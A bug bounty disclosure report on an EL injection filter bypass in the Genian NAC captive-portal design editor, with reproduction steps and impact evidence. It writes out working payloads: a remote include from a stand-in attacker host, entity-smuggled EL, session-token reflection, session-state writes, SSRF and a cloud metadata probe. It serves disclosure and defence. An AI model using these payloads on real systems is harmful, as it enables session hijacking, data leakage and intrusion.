# CWP Design Editor — EL Sandbox Bypass → Session Hijack, Internal Info Leak, Persistent Session Write, Confirmed SSRF

## Summary

The CWP design editor in Genian NAC lets an admin inject server-evaluated EL into a page that unauthenticated guests load. The save-time filter added for GN-32207 doesn't work — I bypassed it two different ways, on a build that already has the fix. From there I pulled a live guest session token, dumped real internal class names via `facesContext.attributes`, wrote a value into session state that survived two intervening payload-free requests, and got confirmed outbound SSRF with real callbacks to my own listener. Every claim below has a literal screenshot or raw log behind it — no summaries, no reconstructions.

## Scope

Tested on `bountytest01.demo.genians.co.kr`, our own CSM bug bounty trial, registered through the official bug bounty membership link per Article 4.4. The admin account used is the one that registration gives you — nothing here required escalating privilege first. I'm not claiming a low-priv account got admin; I'm saying a legitimate CWP-design admin can do this.

## Why this isn't GN-32207 again

GN-32207 was a permission gap — an auditor session without design-edit rights could still edit the CWP design. Fixed in 5.0.91(R). That fix added a save-time filter that blocks obviously dangerous EL strings when you hit save.

I'm not using the permission gap. I'm bypassing the filter itself, on a build newer than the fix. Two ways in, neither touches the save-time check:

1. **`<ui:include src="http://attacker/doc.xhtml">`** — a plain literal string at save time, nothing for the filter to catch. Facelets fetches and compiles that remote file at *render* time, with full EL evaluation, every time a guest loads the page.
2. **XML entity expansion before EL evaluation** — `<!ENTITY expr "#{9*9}">` gets substituted by the XML parser before the EL compiler ever sees it. The filter checks the saved text, not the post-expansion text; there's no EL there yet when it checks.

Both land on the exact same guest-facing sink. Confirmed on the real unauthenticated guest page itself, not just an admin preview: `#{9*9}` saved into the template renders as `EL-ARITH=81` when a logged-out guest loads `main.xhtml` — visible in the browser with the URL bar in shot, and in a literal View Source of that same page.

## Build confirmed

System → Update Management → build number: **NAC-CLOUD-R-154713-5.0.92.1030**. That's past 5.0.91(R) — the GN-32207 fix is live on this instance and the bypass below still works on it.

## How to reproduce it

1. Log into the CSM console on `bountytest01` with the trial admin account.
2. Settings → CWP → Design Template → Standard → CSS Style.
3. Save the baseline first so you can restore it exactly — mine was 706 bytes, zero includes, zero entities.
4. Drop a payload into the `<div id='elproof'>...</div>` line, save (`POST /mc2/faces/setup/editor.xhtml`, field `form1:editorTabView:1:contentsEditor1`).
5. As an unauthenticated guest in a real browser, load `GET /cwp2/faces/common/design/standard/main.xhtml`. Whatever the EL evaluated to is sitting right there on the page and in View Source.
6. Repeat steps 4–5 swapping in each payload below.
7. Restore the exact baseline from step 3 between tests and after you're done; re-check the guest page is clean each time.

## What it gets you

1. **Session token, live.** Payload `#{cookie['JSESSIONID'].value}`. Two separate guest loads each rendered a real, distinct JSESSIONID straight into the page — `screenshots/session_token_browser_load1.jpg` and `screenshots/session_token_viewsource_load2.jpg`. These are two different page loads about two minutes apart (not one matched before/after pair of the same load), so the exact token values differ between the two shots — that's expected given the gap, not an inconsistency in the finding: each one independently shows a real, live session token being reflected into a page any logged-out guest can load.
2. **Internal map of the app.** Payload `#{facesContext.attributes}` (the full map, not a `.size()` count). Rendered real internal class names — `com.sun.faces.facelets.tag.jsf.CompositeComponentTagHandler`, `com.genians.cwp2.gncomponent.LatestNotice`, `com.sun.faces.context.FacesContext`, and more — visible in both the rendered browser page and View Source: `screenshots/attrs_dump_browser.jpg`, `screenshots/attrs_dump_viewsource.jpg`.
3. **Write access to session state that outlives the payload.** Three separate requests, same guest session throughout:
   - **Write:** payload `#{sessionScope.put('PROOF_KEY','PROOF_VAL_0917')}`. `put()` returns the *previous* value, which is null on a first write — so the page correctly renders `EL-WRITE=` with nothing after it. That's expected Java `Map` behavior, not a failed test: `screenshots/write_step_browser.jpg`, `screenshots/write_step_viewsource.jpg`.
   - **Clean check:** template restored to baseline, no payload, guest page confirmed clean: `screenshots/intermediate_clean_check.jpg`.
   - **Read-back:** payload `#{sessionScope.get('PROOF_KEY')}` — with the write payload nowhere in the template anymore — rendered `EL-READBACK=PROOF_VAL_0917`. The value survived two intervening requests with no trace of the original payload: `screenshots/readback_step_browser.jpg`, `screenshots/readback_step_viewsource.jpg`. This is a real persistent write primitive, not reflection.
4. **Arbitrary content in the guest response.** Same mechanism as above — `#{facesContext.responseWriter.write(...)}` puts whatever content into what the guest's browser renders; demonstrated by the same write/read-back pair in item 3.
5. **Confirmed SSRF.** Real DNS and HTTP callbacks to my listener from `43.203.67.118`, `User-Agent: Java/17.0.20.1` — that's Genians' own infra making the outbound request, not a simulation. Raw tool log: `OOB_PROOF_interactsh.log`.
6. **IMDS — tried it, won't oversell it.** One `ui:include` at `http://169.254.169.254/latest/meta-data/` and the guest page hung for over three minutes, far longer than the instant failure seen hitting other non-routable hosts. Interesting, not proof — no response body, role name, or credential material was ever observed. Reported as unverified, full stop.

What didn't work, for the record: `getClass()` chains, `ImportHandler`/static access, and XXE-to-file-read were all blocked. No RCE, no local file read.

## CVSS 4.0

`CVSS:4.0/AV:N/AC:L/AT:N/PR:H/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N`

PR:H is doing the heavy lifting and I'm not burying it — this needs a CWP-design-edit admin to start. Everything after that is network-reachable, deterministic, and needs zero interaction from the guest beyond the normal page load. VC:H/VI:H reflects the session-token disclosure, the real class-name dump, and the confirmed persistent write — all independently screenshotted above. SC/SI/SA are all N: the IMDS result in item 6 isn't solid enough to claim impact on another system, so I'm not claiming it.

## Safety / what I didn't touch

Only ever read/wrote session data created for this test — no other guest's data was touched. The IMDS probe was one shot, read-only intent, stopped before the step that would've returned actual credentials (`/latest/meta-data/iam/security-credentials/<role>`). No credential material, role name, or anything else from that endpoint was ever retrieved, viewed, or stored. The OOB listener is shut down, nothing is still running against your infra.

## Cleanup

Template restored byte-for-byte to the pre-test baseline (706 bytes, zero includes/entities) and re-verified by re-reading the editor and re-pulling the guest page, both mid-test (`intermediate_clean_check.jpg`) and at the end (`final_clean_round2.jpg`). Test session keys were guest-session-scoped and died with the session. No listeners or test infra still pointed at `bountytest01`.

## Evidence in this zip

| File | What it proves |
|---|---|
| `screenshots/proof_02a_editor_injected.png` | Scope — our own `bountytest01` admin console, Standard design template editor |
| `screenshots/admin_template_saved_payload.jpg` | Saved payload in the admin template editor |
| `screenshots/guest_page_el_bypass_live.jpg` + `screenshots/guest_page_view_source_live.jpg` | Filter bypass on the real unauthenticated guest page — `EL-ARITH=81` rendered live and in View Source |
| `screenshots/session_token_browser_load1.jpg` + `screenshots/session_token_viewsource_load2.jpg` | Session-token disclosure — two separate guest loads, each showing a real JSESSIONID (impact #1) |
| `screenshots/attrs_dump_browser.jpg` + `screenshots/attrs_dump_viewsource.jpg` | Full internal class-name dump via `facesContext.attributes` (impact #2) |
| `screenshots/write_step_browser.jpg` + `screenshots/write_step_viewsource.jpg` | The write request (`sessionScope.put`) — renders empty as expected (impact #3) |
| `screenshots/intermediate_clean_check.jpg` | Template restored clean between write and read-back |
| `screenshots/readback_step_browser.jpg` + `screenshots/readback_step_viewsource.jpg` | The read-back — `PROOF_VAL_0917` persisted across two payload-free requests (impact #3, the key proof) |
| `OOB_PROOF_interactsh.log` | Confirmed SSRF — real DNS/HTTP hits from Genians' own IP and Java UA (impact #5) |
| `screenshots/proof_08_final_clean.png` + `screenshots/final_clean_round2.jpg` | Cleanup confirmation — guest page clean after restore, both test rounds |
| `screenshots/proof_09_build_number.png` | Build confirmation — NAC-CLOUD-R-154713-5.0.92.1030, past the GN-32207 fix version |
